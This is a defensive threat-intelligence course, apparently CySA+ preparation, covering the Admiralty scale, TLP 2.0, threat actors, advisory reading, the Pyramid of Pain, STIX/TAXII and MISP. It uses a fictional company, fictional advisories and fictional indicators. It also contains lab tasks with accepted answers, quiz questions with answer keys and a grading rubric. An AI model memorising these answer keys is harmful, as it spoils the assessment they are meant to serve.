<tr><td>A Completely reliable</td><td>No doubt about authenticity, trustworthiness or competence; a history of complete reliability</td><td>1 Confirmed by other sources</td><td>Confirmed by other independent sources; logical; consistent with other information</td></tr>
<tr><td>B Usually reliable</td><td>Minor doubt; a history of valid information most of the time</td><td>2 Probably true</td><td>Not confirmed; logical; consistent with other information on the subject</td></tr>
<tr><td>C Fairly reliable</td><td>Doubt; has provided valid information in the past</td><td>3 Possibly true</td><td>Not confirmed; reasonably logical; agrees with some other information</td></tr>
<tr><td>D Not usually reliable</td><td>Significant doubt; has provided valid information in the past</td><td>4 Doubtful</td><td>Not confirmed; possible but not logical; no other information on the subject</td></tr>
<tr><td>E Unreliable</td><td>Lacks authenticity, trustworthiness and competence; a history of invalid information</td><td>5 Improbable</td><td>Not confirmed; not logical; contradicted by other information</td></tr>
<tr><td>F Reliability cannot be judged</td><td>No basis for evaluating the source, such as a brand-new source</td><td>6 Truth cannot be judged</td><td>No basis exists for evaluating the information</td></tr>
</table>
<p>A new source is F, not E. E means the source has a track record and the record is bad. F means there is no record at all. The same logic applies to 6 versus 5. MISP, which you will use tomorrow, has an <code>admiralty-scale</code> taxonomy so you can tag every event with these ratings.</p>
<p>Analysts also state <strong>confidence</strong> in their own conclusions. Most teams use three levels. <strong>High confidence</strong> means the judgment rests on high-quality information from several sources. <strong>Moderate confidence</strong> means the information is credible but could be read more than one way, or is not fully corroborated. <strong>Low confidence</strong> means the information is thin, questionable or fragmented. To describe likelihood, U.S. intelligence products use a fixed scale of words: almost no chance, very unlikely, unlikely, roughly even chance, likely, very likely, almost certain. Using the same words every time stops readers guessing what "probably" meant to you.</p>
<p>Good intelligence has four properties you can test it against: it is <strong>timely</strong> (still true when you act on it), <strong>relevant</strong> (about threats to you), <strong>accurate</strong> (correct and specific), and <strong>actionable</strong> (someone can do something with it). A perfectly accurate report about an actor that only targets South American banks fails the relevance test at Kestrel.</p>

<h4>Sharing safely: Traffic Light Protocol 2.0</h4>
<p>The <strong>Traffic Light Protocol (TLP)</strong> is a set of labels, maintained by FIRST, that tell the recipient how far they may share something. Version 2.0, released in 2022, renamed TLP:WHITE to TLP:CLEAR and added TLP:AMBER+STRICT. The label is set by the source and travels with the information. It is about sharing, not about classification or encryption.</p>
<table>
<tr><th>Label</th><th>Who the recipient may share with</th><th>Typical use</th></tr>
<tr><td><strong>TLP:RED</strong></td><td>No one. For the eyes and ears of the individual recipients only, usually in a meeting or a call.</td><td>A victim tells a few named people about an ongoing breach before it is contained.</td></tr>
<tr><td><strong>TLP:AMBER+STRICT</strong></td><td>Only within the recipient's own organization, on a need-to-know basis.</td><td>An ISAC member shares details that could identify them and wants it to stay inside each recipient company.</td></tr>
<tr><td><strong>TLP:AMBER</strong></td><td>Within the recipient's organization <em>and its clients</em>, on a need-to-know basis.</td><td>An MSSP receives a detailed report and may pass it to the client companies it protects, such as Kestrel, if they need it.</td></tr>
<tr><td><strong>TLP:GREEN</strong></td><td>Within the recipient's community (for example, other ISAC members or peers in the sector), but not through public channels.</td><td>Indicators useful to the whole sector that the source does not want on a public website.</td></tr>
<tr><td><strong>TLP:CLEAR</strong></td><td>Anyone, with no limit, subject to normal copyright rules.</td><td>Public government advisories and vendor blog posts.</td></tr>
</table>
<p>Two practical rules. When you combine information from several sources into one product, the product takes the most restrictive label of its parts, or you split the restricted parts out. And if you are not sure whether you may share something, ask the source; do not guess downward.</p>
<div class="callout"><strong>Exam tip:</strong> the difference between AMBER and AMBER+STRICT is clients. AMBER allows the recipient's clients; AMBER+STRICT stops at the recipient's own organization. If a question mentions TLP:WHITE, that is the old name for TLP:CLEAR.</div>

<h4>Threat actors and what drives them</h4>
<p>Knowing who is likely to attack you, and why, tells you what they will go after and how hard they will try. CySA+ uses these categories.</p>
<table>
<tr><th>Actor type</th><th>Main motivation</th><th>Typical behavior</th><th>What it means for Kestrel</th></tr>
<tr><td>Nation-state</td><td>Espionage, strategic advantage, prepositioning for future disruption</td><td>Patient, well-resourced, custom tools, long dwell time, careful operational security. Often called an <strong>advanced persistent threat (APT)</strong>.</td><td>Pump and flow-control designs are valuable intellectual property; OT access could matter in a conflict.</td></tr>
<tr><td>Organized crime</td><td>Financial gain</td><td>Ransomware, data extortion, business email compromise. Often a ransomware-as-a-service model where <strong>affiliates</strong> rent the malware and share profits with the developers.</td><td>Manufacturers are favorite ransomware targets because downtime on the plant floor is expensive, which raises the pressure to pay.</td></tr>
<tr><td>Hacktivist</td><td>Ideology, protest, publicity</td><td>Defacement, DDoS, leaking data to embarrass</td><td>Low likelihood unless Kestrel becomes part of a public controversy.</td></tr>
<tr><td>Insider threat</td><td>Revenge, money, or simply a mistake</td><td>Intentional insiders steal or sabotage using legitimate access. Unintentional insiders misconfigure systems or fall for phishing.</td><td>An engineer leaving for a competitor with CAD files is a realistic scenario.</td></tr>
<tr><td>Unskilled attacker (script kiddie)</td><td>Curiosity, notoriety</td><td>Public tools and exploits, noisy</td><td>Mostly caught by basic controls, but an unpatched internet-facing system is still at risk.</td></tr>
<tr><td>Supply chain actor</td><td>Varies</td><td>Compromise a supplier or software vendor to reach its customers</td><td>Kestrel's ERP vendor, CAD software and plant equipment vendors with remote access are all paths in.</td></tr>
</table>
<p>Other motivations you may see: disruption or chaos, war, and competitive advantage (a competitor stealing bids). Motivation predicts behavior. An espionage actor wants to stay hidden for months and will avoid noisy actions. A ransomware affiliate needs to be loud at the end, because encryption and a ransom note are the business model.</p>

<h4>Reading a government advisory</h4>
<p>CISA-style advisories follow a consistent layout. Once you know it, you can pull what you need out of a 20-page document in minutes.</p>
<ol>
<li><strong>Header:</strong> identifier, release date, TLP label, and the agencies involved.</li>
<li><strong>Summary:</strong> who the actor is, what they target, the key actions recommended. Read this first, then decide whether the rest is relevant to you.</li>
<li><strong>Technical details:</strong> the intrusion described phase by phase, usually in ATT&amp;CK order. This is where the TTPs live.</li>
<li><strong>ATT&amp;CK mapping table:</strong> technique IDs with a short description of how this actor used each one.</li>
<li><strong>Indicators of compromise:</strong> IPs, domains, hashes, file names, with the dates they were seen. Note those dates: they tell you how stale the list is.</li>
<li><strong>Detection guidance:</strong> what to look for in logs. Often the most useful section for hunting.</li>
<li><strong>Mitigations:</strong> hardening steps, often mapped to CISA's Cross-Sector Cybersecurity Performance Goals.</li>
</ol>
<p>Your job when an advisory lands is to produce a <strong>structured intel summary</strong>: a short, consistent record that the rest of the SOC can read in two minutes. Kestrel's template has these fields:</p>
<table>
<tr><th>Field</th><th>What to write</th></tr>
<tr><td>Source and date</td><td>Advisory ID, publisher, release date, TLP</td></tr>
<tr><td>Actor and aliases</td><td>Name used in the advisory, other names if given</td></tr>
<tr><td>Actor type and motivation</td><td>Nation-state espionage, financially motivated crime, and so on</td></tr>
<tr><td>Targeting</td><td>Sectors, regions, technologies</td></tr>
<tr><td>Relevance to Kestrel</td><td>Do we match the target profile? Do we run the targeted technology?</td></tr>
<tr><td>Key TTPs</td><td>Technique IDs with one line each on how the actor uses them</td></tr>
<tr><td>Indicators</td><td>Counts by type, dates seen, expected shelf life</td></tr>
<tr><td>Detection and hunt ideas</td><td>What Kestrel could look for in its own data</td></tr>
<tr><td>Recommended actions</td><td>Patch, configure, hunt, detect, brief</td></tr>
<tr><td>Confidence and rating</td><td>Admiralty rating of the source and information; your confidence in relevance</td></tr>
</table>
<div class="callout"><strong>Exam tip:</strong> if a scenario says an advisory's indicators are several months old and asks what is MOST useful to the SOC, the answer is almost always the TTPs and detection guidance, not the IP list.</div>
` },
      lab: {
        title: 'Intel desk: the Week 9 queue and two advisories',
        intro: `<p>Monday, 8 March 2027, 07:00 CST. Two advisories about threats to manufacturers, AA27-063A (COPPER FOUNDRY) and AA27-048A (SLAG RIVER), reached Kestrel's Threat Intel Platform through the advisory feed this morning, and ten intel-driven tickets are waiting in the SOC Console: indicator matches, a retrospective sweep hit, a sharing request, the new advisory itself and hunting leads. Work the queue first, using each ticket's Investigate buttons to run the searches in Kestrel Search and open the Intel Platform. Some tickets touch Tuesday's and Wednesday's topics; the model answers explain them. Then read both advisories inside the Intel Platform the way you would before writing a structured intel summary, and rate three intel inbox items for Marcus Chen.</p>
<p>Both advisories are fictional and were written for this course in the general style of U.S. government cybersecurity advisories. They were not issued by CISA or any agency. In the Intel Platform each advisory is an event: the full advisory text is the event report, the ATT&amp;CK table is the list of galaxy clusters (with the "Use" column as each cluster's comment), and the indicators are the attributes.</p>`,
        console: 'w9-queue',
        tools: [
          { id: 'intel', scenario: 'w09-advisories', label: 'Open the advisories in the Threat Intel Platform' },
          { id: 'attack', scenario: 'w09-advisories', label: 'Open the advisory layers in the ATT&CK Navigator' }
        ],
        steps: [
          { text: 'Open the SOC Console and read all ten w9-queue tickets before opening one. Then work KST-9101 to KST-9103: run each ticket\'s searches and open the Intel Platform from its Investigate buttons before you choose disposition, priority, technique and escalation, and write a one-line analyst note.', min: 17 },
          { text: 'Work KST-9104 to KST-9106. For KST-9104, open event 102 in the Intel Platform and read its report before you decide.', min: 16 },
          { text: 'Work KST-9107 to KST-9110. For each ticket, note whether it started from an indicator or from behavior, and whether it turned out to matter.', min: 21 },
          { text: 'In the Threat Intel Platform, open AA27-063A (event 102). Read the event report, the COPPER FOUNDRY threat-actor cluster and the attribute list, including first-seen and last-seen dates. Answer tasks 1 to 3.', min: 9 },
          { text: 'Open AA27-048A (event 101) and compare its ATT&CK clusters with event 102. Confirm it in the ATT&CK Navigator: open a new tab, Create Layer from Other Layers with score expression a > 0 and b > 0 (a and b are the two advisory tabs) (task 4).', min: 6 },
          { text: 'Rate inbox items I-1, I-2 and I-3 below with the Admiralty code, and decide the TLP label I-1 must carry inside Kestrel (tasks 5 to 8).', min: 6 }
        ],
        data: `<h4>Intel inbox, 8 March 2027</h4>
<table>
<tr><th>Item</th><th>Source</th><th>Content</th><th>Corroboration</th></tr>
<tr><td>I-1</td><td>MFG-ISAC member post. The member has shared 14 reports in the ISAC over two years; 13 were accurate and one had a minor error in a date. The poster asks that the post be shared only inside each recipient's own organization and not with recipients' clients or partners.</td><td>COPPER FOUNDRY phishing pages imitating a CAD software vendor's license portal were sent to engineers at two pump manufacturers last week.</td><td>A second ISAC member independently reported the same pages, and a commercial vendor report published the same week describes them.</td></tr>
<tr><td>I-2</td><td>Post on a closed criminal forum, monitored by Kestrel's commercial intel provider. The posting account was created two days ago and has no history.</td><td>Offers "VPN access to a Missouri pump maker, 1,000+ employees" for sale.</td><td>No other source mentions it.</td></tr>
<tr><td>I-3</td><td>Blog post by a small security vendor. Its past reporting has been valid at times but has also included several significant errors.</td><td>Claims SLAG RIVER affiliates are now also exploiting a backup software flaw.</td><td>Agrees with one other open-source post; not confirmed.</td></tr>
</table>`,
        tasks: [
          { q: 'AA27-063A (event 102): what is COPPER FOUNDRY\'s motivation? (one word)', accept: ['espionage', 'cyber espionage', 'cyberespionage', 'cyber-espionage'], hint: 'Read the event report summary, or open the COPPER FOUNDRY threat-actor cluster and read its Motivation field.', explain: 'The report describes an actor assessed to work for a foreign government, collecting engineering drawings, CAD models and bid documents. That is espionage. A ransomware affiliate such as SLAG RIVER would be financially motivated.' },
          { q: 'How many IPv4 indicators does event 102 hold?', accept: ['5', 'five'], hint: 'Count the ip-dst and ip-src attributes in event 102.', explain: 'Five: 198.51.100.83, 198.51.100.84, 203.0.113.142 and 203.0.113.143 (ip-dst) and 203.0.113.65 (ip-src, the VPN sign-in source). Event 102 has ten indicators in all, with two hashes inside file objects.' },
          { q: 'On what date were AA27-063A\'s indicators last seen? (YYYY-MM-DD)', accept: ['2027-02-10', '10 february 2027', 'february 10, 2027', 'february 10 2027', 'feb 10 2027', 'feb 10, 2027', '10 feb 2027', '02/10/2027', '2/10/2027'], hint: 'Read the last_seen column of the attribute list.', explain: 'Every indicator was last seen on 2027-02-10, almost a month before the advisory reached Kestrel. The report itself says the actor rotates infrastructure every few weeks, so these values are already likely stale: use them for a retrospective sweep and spend your effort on the behaviors.' },
          { q: 'Which ATT&CK technique ID appears in both advisories?', accept: ['t1567.002'], hint: 'Compare the galaxy clusters of events 101 and 102, or, in the Navigator, Create Layer from Other Layers with a > 0 and b > 0 and find the cell scored 1.', explain: 'T1567.002 Exfiltration to Cloud Storage is the only shared technique: COPPER FOUNDRY uses a renamed rclone, and SLAG RIVER uses rclone before encryption. A single detection for large rclone-style uploads covers both actors, which makes it a high-value detection for Kestrel.' },
          { q: 'Give the Admiralty rating (letter and number) for inbox item I-1.', accept: ['b1', 'b-1', 'b 1', 'b/1'], hint: 'Rate the source and the information separately. How often has this member been right? Is the content confirmed by independent sources?', explain: 'The member has a history of valid information with one minor error: B, usually reliable. The content was confirmed independently by another member and a vendor report: 1, confirmed by other sources. B1.' },
          { q: 'What source reliability letter should inbox item I-2 get?', accept: ['f'], hint: 'Is there a bad track record, or no track record at all?', explain: 'A brand-new account with no history gives no basis for judging the source, so it is F (reliability cannot be judged). E would mean a known source with a history of invalid information. Even so, I-2 is worth a quiet check of VPN logs, because a sale of access to a Missouri pump maker would fit Kestrel. Keep it in mind on Thursday.' },
          { q: 'Which TLP 2.0 label should I-1 carry, given the poster\'s sharing request?', accept: ['tlp:amber+strict', 'amber+strict', 'tlp amber+strict', 'tlp:amber strict', 'amber strict'], hint: 'Inside the recipient organization only, and explicitly not to clients.', explain: 'TLP:AMBER+STRICT limits sharing to the recipient\'s own organization. TLP:AMBER would also allow sharing with the recipient\'s clients, which the poster ruled out.' },
          { q: 'What information credibility number should inbox item I-3 get?', accept: ['3', 'three'], hint: 'Rate the claim, not the vendor. Is it confirmed? Does it agree with anything else?', explain: 'The claim is not confirmed, but it is reasonably logical and agrees with one other open-source post: 3, possibly true. It is not 2, which needs the claim to be consistent with everything else known on the subject, and it is not 4, because it does have some support. The source is C or D (valid at times, several significant errors), so the full rating is C3 or D3: worth a note in the SLAG RIVER event and a check that Kestrel\'s backup software is patched, but not a hunt by itself.' }
        ]
      },
      check: { questions: [
        { q: 'Kestrel\'s CISO asks the intel analyst to find out which ransomware groups are hitting Midwest manufacturers and how they get in. In which phase of the intelligence life cycle is this request made?', options: ['Collection', 'Direction', 'Analysis', 'Feedback'], answer: 1, explain: 'Stating what decision-makers need to know is direction (planning and requirements). The request becomes a priority intelligence requirement that drives collection.' },
        { q: 'An analyst merges three feeds, removes duplicate indicators, and converts every timestamp to UTC before loading them into MISP. Which phase is this?', options: ['Processing', 'Analysis', 'Dissemination', 'Collection'], answer: 0, explain: 'Converting raw material into a usable, normalized form is processing. Analysis comes next, when someone judges what the data means.' },
        { q: 'After a month of using an intel feed, Tier 3 tells the intel team that its IP lists produced hundreds of false positives but its technique write-ups led to two good hunts. The intel team changes what it collects. Which phase does Tier 3\'s report represent?', options: ['Dissemination', 'Processing', 'Feedback', 'Direction'], answer: 2, explain: 'Consumers telling producers what worked and what did not is feedback, and it leads to adjusted requirements for the next cycle.' },
        { q: 'A board member wants a short briefing on whether foreign espionage against U.S. pump manufacturers is increasing and what it could cost the business. What type of intelligence should the SOC provide?', options: ['Technical', 'Tactical', 'Operational', 'Strategic'], answer: 3, explain: 'Long-horizon trends and business risk for executives are strategic intelligence. A list of hashes (technical) or ATT&CK techniques (tactical) would not answer the board\'s question.' },
        { q: 'Kestrel\'s after-hours MSSP receives an ISAC report marked TLP:AMBER. It describes a campaign against manufacturers, and Kestrel is one of the MSSP\'s clients. What may the MSSP do with the report?', options: ['Nothing; AMBER cannot leave the analyst who received it', 'Share it with Kestrel\'s SOC on a need-to-know basis', 'Post it to a public blog with the indicators removed', 'Share it with every ISAC member and all of their customers'], answer: 1, explain: 'TLP:AMBER allows sharing within the recipient organization and with its clients on a need-to-know basis. Kestrel is the MSSP\'s client and needs the details. If the label were AMBER+STRICT, the report would have to stay inside the MSSP. Public posting would require TLP:CLEAR.' },
        { q: 'A post on a criminal forum comes from an account created yesterday. The analyst has no way to judge whether the account is trustworthy. Which Admiralty source rating applies?', options: ['A', 'C', 'E', 'F'], answer: 3, explain: 'F means reliability cannot be judged, which fits a source with no history. E is for a source with a known history of invalid information, which is a different situation.' },
        { q: 'Which threat actor is MOST likely to stay quiet in a network for months while copying engineering designs?', options: ['A hacktivist group protesting the company', 'A ransomware affiliate', 'A nation-state espionage actor', 'An unskilled attacker using public exploits'], answer: 2, explain: 'Espionage actors are motivated to collect information over time without being noticed. Ransomware affiliates eventually need to be loud, and hacktivists want publicity.' },
        { q: 'A government advisory published today lists IP addresses last seen four months ago and a detailed description of how the actor creates persistence. What should the SOC prioritize?', options: ['Blocking the IP addresses at the firewall and closing the advisory', 'Hunting for the persistence behavior described in the technical details', 'Waiting for a fresher indicator list from a commercial vendor', 'Forwarding the advisory to all employees'], answer: 1, explain: 'Old indicators are likely stale because actors rotate infrastructure. Behavior (TTPs) changes slowly, so hunting for the persistence method is the most useful action. Blocking the IPs costs little and can still be done, but it should not be the main response.' },
        { q: 'Which source would MOST likely give Kestrel early, sector-specific warning that peers are being hit by a new campaign?', options: ['The Manufacturing ISAC', 'MS-ISAC', 'A general antivirus vendor\'s annual report', 'The CVE list'], answer: 0, explain: 'ISACs are built for peers in a sector to share what is hitting them, often before public reporting. MS-ISAC serves state, local, tribal and territorial governments, not private manufacturers.' },
        { q: 'An analyst writes, "We assess with moderate confidence that the actor is likely to target Kestrel within six months." What does "moderate confidence" tell the reader?', options: ['The information is credible but not fully corroborated, or could be read more than one way', 'The judgment rests on high-quality information from several independent sources', 'The analyst has no information and is guessing', 'The source is rated C in the Admiralty code'], answer: 0, explain: 'Moderate confidence means credible information that is not fully corroborated or is open to other interpretations. Confidence describes the analyst\'s judgment, while the Admiralty code rates the source and the information separately.' }
      ] },
      submit: {
        prompt: 'Write the structured intel summary for Advisory AA27-063A as you would post it to the Kestrel SOC channel. Start with a two-sentence bottom line up front. Then give: actor, type and motivation; targeting and why Kestrel is or is not in scope; the five TTPs you consider most important for Kestrel, each with its ATT&CK ID and one line on how the actor uses it; how the SOC should treat the indicators, given their dates; three recommended actions with owners; the TLP label for your summary; and your confidence that Kestrel is a likely target, with the reason.',
        minWords: 220,
        rubric: [
          'Bottom line up front states the threat and the action in two sentences',
          'Actor, motivation and targeting are correct and Kestrel\'s relevance is argued from facts in the advisory',
          'Five TTPs with correct ATT&CK IDs, chosen for Kestrel\'s environment',
          'Indicator handling reflects their observed dates and the actor\'s infrastructure rotation',
          'TLP label and a stated confidence level with a reason'
        ]
      }
    },
    {
      n: 2,
      title: 'Threat intel platforms',
      learn: { html: `
<p>Yesterday you read advisories by hand. That works for two documents. It does not work for the hundreds of reports, feeds and ISAC posts a SOC receives each month. Today you learn how intelligence is stored, shared and pushed into detection tools: the standards (STIX and TAXII), the platforms (MISP and OpenCTI), and the decisions an analyst makes so that a platform produces detections instead of noise. First, a model that explains which intelligence is worth the effort.</p>

<h4>IOCs, IOAs and TTPs</h4>
<div class="lesson-video" data-video="w09d2-ioc-ttp-pyramid"></div>
<ul>
<li>An <strong>indicator of compromise (IOC)</strong> is an artifact that shows a system was probably compromised: a hash of known malware, a C2 domain, an IP address, a file path, a registry key. IOCs are usually matched exactly, often after the fact.</li>
<li>An <strong>indicator of attack (IOA)</strong> describes behavior that shows an attack in progress, whatever the specific file or address: "Word starts PowerShell that connects to the internet," or "a non-security process opens LSASS with read access."</li>
<li><strong>TTPs</strong> (tactics, techniques and procedures) describe how a particular actor operates. A TTP-based detection looks for the behavior, so it still works when the actor changes tools or servers.</li>
</ul>
<p>IOCs are cheap to use: paste them into a blocklist or a search and you are done. Their weakness is that they are also cheap for the attacker to change.</p>

<h4>The Pyramid of Pain</h4>
<p>David Bianco's Pyramid of Pain (2013) ranks indicator types by how much pain it causes the attacker when defenders detect and deny them. The higher you detect, the more it costs the attacker to get around you.</p>
<table>
<tr><th>Level (top to bottom)</th><th>Pain to the attacker</th><th>Example</th><th>Why</th></tr>
<tr><td>TTPs</td><td>Tough</td><td>Dumping LSASS with rundll32 and comsvcs.dll; persistence through fake Windows scheduled tasks</td><td>The actor must learn and practice a new way of operating.</td></tr>
<tr><td>Tools</td><td>Challenging</td><td>Detecting rclone by its behavior, or a specific implant family by its code</td><td>The actor must find or build a new tool and test it.</td></tr>
<tr><td>Network/host artifacts</td><td>Annoying</td><td>A distinctive user agent, a URI pattern, a registry key, a named pipe, a scheduled task name</td><td>The actor must change and redeploy the tool configuration.</td></tr>
<tr><td>Domain names</td><td>Simple</td><td>update-cdn-sync.test</td><td>Registering a new domain costs a few dollars and minutes.</td></tr>
<tr><td>IP addresses</td><td>Easy</td><td>198.51.100.83</td><td>Cloud servers and proxies give a new IP in seconds.</td></tr>
<tr><td>Hash values</td><td>Trivial</td><td>SHA-256 of wdsync.exe</td><td>Changing one byte, or recompiling, gives a new hash.</td></tr>
</table>
<p>This does not make low-level indicators worthless. They are fast to deploy, almost never false-positive when correct, and great for scoping once you know what you are looking for. But a SOC that only matches IOCs is always one infrastructure change behind. On Thursday you will see exactly that: an IOC sweep that finds nothing, and a TTP hunt that finds the intrusion.</p>
<div class="callout"><strong>Exam tip:</strong> if a question asks which indicator type is hardest for an adversary to change, or which detection gives the most durable value, the answer is TTPs. If it asks which is easiest to change, the answer is hash values.</div>

<h4>Indicators expire</h4>
<p>Every indicator has a shelf life. Attackers abandon IPs within days or weeks, and IP addresses get reassigned to innocent customers of the same hosting provider. Domains last a bit longer. A hash lasts until the attacker recompiles. Good practice:</p>
<ul>
<li>Record <strong>first seen</strong> and <strong>last seen</strong> dates for every indicator, and set an expiry when you load it into detection tools.</li>
<li>Prefer recent, specific indicators for blocking. Use older indicators for <strong>retrospective searches</strong> (looking back through stored logs) rather than real-time alerts.</li>
<li>Check indicators against lists of known-good values before deploying. A public DNS resolver, a large cloud provider's shared address, or a popular CDN in an IOC list will alert on half the company.</li>
</ul>
<p>Platforms can automate part of this. MISP supports decaying models, which lower an attribute's score as time passes since it was last seen or sighted, so stale indicators drop out of detection exports instead of alerting forever.</p>

<h4>STIX 2.1: a common language for intelligence</h4>
<p><strong>STIX (Structured Threat Information Expression)</strong> is an OASIS standard for representing threat intelligence as JSON objects, so that different tools and organizations can exchange it without re-typing. Version 2.1 is current. STIX defines several kinds of objects:</p>
<table>
<tr><th>Category</th><th>Purpose</th><th>Examples</th></tr>
<tr><td>STIX Domain Objects (SDOs)</td><td>Higher-level intelligence concepts</td><td>attack-pattern, campaign, course-of-action, grouping, identity, indicator, infrastructure, intrusion-set, location, malware, malware-analysis, note, observed-data, opinion, report, threat-actor, tool, vulnerability</td></tr>
<tr><td>STIX Cyber-observable Objects (SCOs)</td><td>Facts observed on networks and hosts</td><td>ipv4-addr, domain-name, url, file, email-addr, process, user-account, windows-registry-key, network-traffic</td></tr>
<tr><td>STIX Relationship Objects (SROs)</td><td>Connect other objects</td><td><strong>relationship</strong> (for example indicator "indicates" intrusion-set, intrusion-set "uses" attack-pattern) and <strong>sighting</strong> ("this indicator was seen here, this many times")</td></tr>
<tr><td>Meta objects</td><td>Support the others</td><td>marking-definition (used for TLP), language-content, extension-definition</td></tr>
</table>
<p>A few distinctions come up often. A <strong>threat-actor</strong> is the individual or group behind activity. An <strong>intrusion-set</strong> is a grouped set of behaviors and resources believed to come from one organization, which is how most named groups (like COPPER FOUNDRY) are modeled when the real people behind them are unknown. A <strong>campaign</strong> is a set of activity over a period of time against specific targets. An <strong>indicator</strong> holds a detection pattern. <strong>Observed-data</strong> records raw facts that were seen. Objects travel together in a <strong>bundle</strong>.</p>
<p>Here is a small bundle: an indicator for SLAG RIVER's payload domain, the intrusion set, and the relationship that connects them.</p>
<pre class="data">{
  "type": "bundle",
  "id": "bundle--5d0092c5-5f74-4287-9642-33f4c354e56d",
  "objects": [
    {
      "type": "indicator",
      "spec_version": "2.1",
      "id": "indicator--8e2e2d2b-17d4-4cbf-938f-98ee46b3cd3f",
      "created": "2027-02-17T14:00:00.000Z",
      "modified": "2027-02-17T14:00:00.000Z",
      "name": "SLAG RIVER payload host",
      "indicator_types": ["malicious-activity"],
      "pattern": "[domain-name:value = 'docs-share-review.test']",
      "pattern_type": "stix",
      "valid_from": "2027-02-17T14:00:00Z",
      "valid_until": "2027-05-17T14:00:00Z"
    },
    {
      "type": "intrusion-set",
      "spec_version": "2.1",
      "id": "intrusion-set--4e78f46f-a023-4e5f-bc24-71b3ca22ec29",
      "created": "2027-02-17T14:00:00.000Z",
      "modified": "2027-02-17T14:00:00.000Z",
      "name": "SLAG RIVER",
      "primary_motivation": "personal-gain"
    },
    {
      "type": "relationship",
      "spec_version": "2.1",
      "id": "relationship--6a1c3e0b-2d4f-4b8a-a6e1-0c9d7b5f3e21",
      "created": "2027-02-17T14:00:00.000Z",
      "modified": "2027-02-17T14:00:00.000Z",
      "relationship_type": "indicates",
      "source_ref": "indicator--8e2e2d2b-17d4-4cbf-938f-98ee46b3cd3f",
      "target_ref": "intrusion-set--4e78f46f-a023-4e5f-bc24-71b3ca22ec29"
    }
  ]
}</pre>
<p>Notice the parts. Every object has a <code>type</code>, a <code>spec_version</code>, and an <code>id</code> made of the type plus a UUID. Domain objects carry <code>created</code> and <code>modified</code> timestamps. An indicator must have a <code>pattern</code>, a <code>pattern_type</code> and a <code>valid_from</code>, and should have a <code>valid_until</code> so tools know when to stop matching. The STIX patterning language puts each comparison in square brackets and can combine them, for example <code>[file:hashes.'SHA-256' = '39fac30c...'] OR [ipv4-addr:value = '192.0.2.144']</code>.</p>

<h4>TAXII 2.1: moving STIX between systems</h4>
<p><strong>TAXII (Trusted Automated Exchange of Intelligence Information)</strong> is the companion OASIS standard for transporting STIX over HTTPS. STIX is the language; TAXII is the delivery service. A TAXII server offers:</p>
<ul>
<li>A <strong>discovery</strong> endpoint (<code>/taxii2/</code>) that lists the server's API roots.</li>
<li><strong>API roots</strong>, each a separate group of content, such as one per sharing community.</li>
<li><strong>Collections</strong> inside each API root: named sets of STIX objects that clients can read from and, if permitted, add to. Collections follow a request and response model.</li>
</ul>
<p>The 2.1 specification also mentions channels for publish and subscribe, but leaves them undefined, so in practice everything runs through collections. A client polling an ISAC collection for indicators added since 1 March looks like this:</p>
<pre class="data">GET /api1/collections/91a7b528-80eb-42ed-a74d-c6fbd5a26116/objects/?added_after=2027-03-01T00:00:00Z&amp;match[type]=indicator HTTP/1.1
Host: taxii.mfg-isac.example
Accept: application/taxii+json;version=2.1
Authorization: Basic ...</pre>
<p>CISA's Automated Indicator Sharing service and many ISACs distribute indicators this way, and both MISP and OpenCTI can act as TAXII clients.</p>

<h4>MISP</h4>
<p><strong>MISP</strong> (originally the Malware Information Sharing Platform) is a free, open-source threat intelligence platform used by CERTs, ISACs and SOCs around the world. Its data model is built around a few objects you need to know well.</p>
<table>
<tr><th>Concept</th><th>What it is</th><th>Example</th></tr>
<tr><td>Event</td><td>A container for one piece of intelligence: a report, an incident, a campaign. Has an info line, a date, a threat level (High, Medium, Low, Undefined), an analysis state (Initial, Ongoing, Completed) and a distribution level.</td><td>"SLAG RIVER phishing and ransomware: AA27-048A plus MFG-ISAC addendum"</td></tr>
<tr><td>Attribute</td><td>One indicator or piece of context inside an event. Has a <strong>category</strong> (such as Network activity, Payload delivery, Artifacts dropped), a <strong>type</strong> (such as ip-dst, domain, url, sha256, email-src, user-agent, filename, text), a value, a comment, and the <strong>to_ids</strong> flag.</td><td>Category Network activity, type domain, value docs-share-review.test, to_ids on</td></tr>
<tr><td>Object</td><td>A group of related attributes built from a template, so they stay together.</td><td>A file object holding the name, size, SHA-256 and MD5 of one sample</td></tr>
<tr><td>Tag</td><td>A label from a controlled vocabulary called a <strong>taxonomy</strong>. Applied to events or attributes.</td><td><code>tlp:amber</code>, <code>admiralty-scale:source-reliability="b"</code></td></tr>
<tr><td>Galaxy and cluster</td><td>A galaxy is a large knowledge base (threat actors, malware families, ATT&amp;CK techniques); each entry is a cluster. Attaching a cluster links your event to shared knowledge.</td><td><code>misp-galaxy:mitre-attack-pattern="Inhibit System Recovery - T1490"</code></td></tr>
<tr><td>Sighting</td><td>A record that someone saw an attribute. Type 0 is a sighting, type 1 a false positive, type 2 an expiration.</td><td>Kestrel adds a sighting when its sweep matches docs-share-review.test</td></tr>
<tr><td>Feed</td><td>A remote source MISP pulls on a schedule, in MISP, CSV or free-text format.</td><td>An open-source feed of phishing domains, refreshed daily</td></tr>
<tr><td>Warninglist</td><td>Lists of known-benign or high-noise values (public DNS resolvers, top websites, cloud provider ranges, private IP ranges). MISP warns when an attribute matches one.</td><td>A warning when someone adds a big CDN address as an IOC</td></tr>
</table>
<p>MISP also <strong>correlates</strong> automatically: when the same value appears in two events, it links them, which is how analysts discover that two "separate" reports describe one actor.</p>
<p><strong>Distribution</strong> controls how far an event travels when your MISP is connected to others: <em>Your organisation only</em>, <em>This community only</em>, <em>Connected communities</em>, <em>All communities</em>, or a named <em>Sharing group</em>. Attributes can inherit the event's setting. Distribution is enforced by the software; TLP tags tell humans the rules. Set both, and keep them consistent.</p>

<h4>The to_ids flag: the most important checkbox in MISP</h4>
<p>The <strong>to_ids</strong> flag (shown as "IDS" in the interface) says: this value is good enough to detect on. Exports built for detection tools, such as the NIDS rule export, the text exports and the API with <code>to_ids</code> set, include only flagged attributes. Everything else stays in the event as context for analysts. Getting this wrong is the main reason intel platforms flood SOCs with false positives.</p>
<table>
<tr><th>Set to_ids ON when the value is...</th><th>Leave to_ids OFF when the value is...</th></tr>
<tr><td>Attacker-controlled: a C2 IP or domain, a phishing domain, a payload URL</td><td>Shared with legitimate use: a shared hosting or CDN address, a popular cloud service</td></tr>
<tr><td>Attacker-created: the hash of the actor's malware</td><td>Legitimate software the actor abused: the hash of a signed remote-support installer or an unmodified admin tool</td></tr>
<tr><td>Specific: a sender address the actor registered</td><td>Generic: a file name like <code>setup.exe</code>, a common user agent, an email subject line</td></tr>
